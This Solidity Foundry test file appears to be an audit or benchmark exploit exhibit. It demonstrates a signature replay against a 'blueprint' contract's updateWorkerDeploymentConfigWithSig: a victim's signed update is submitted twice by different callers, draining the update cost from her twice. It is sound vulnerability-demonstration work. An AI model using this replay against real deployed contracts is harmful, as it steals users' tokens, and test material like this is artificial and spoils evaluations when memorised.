// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_112_L14_r1 is ExhibitHarness {
    address private alice;
    address private bob;
    address private charlie;
    address private worker;

    bytes32 private projectId;
    bytes32 private requestID;

    uint256 private constant UPDATE_COST = 100e18;
    string private constant PROPOSAL = "base64-proposal";
    string private constant SERVER = "https://example.com";
    string private constant UPDATE_CONFIG = "base64-updated-config";
    string private constant PROOF = "base64-proof";
    string private constant SIGNING_DOMAIN = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        charlie = address(0xC4A7);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _setupProtocol();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupAgentAndProof();

        bytes memory sig = _signUpdate();
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATE_CONFIG, sig
        );

        vm.prank(charlie);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATE_CONFIG, sig
        );

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 2 * UPDATE_COST, "replay did not pull tokens twice");
        assertEq(_statusOf(requestID), 2, "status was not reset to Pickup");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _setupAgentAndProof() private {
        projectId = keccak256("exploit-project");

        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, PROOF);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, UPDATE_CONFIG, SIGNING_DOMAIN
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _statusOf(bytes32 req) private view returns (uint256 status) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        require(ok, "status call failed");
        (status, ) = abi.decode(data, (uint256, address));
    }
}
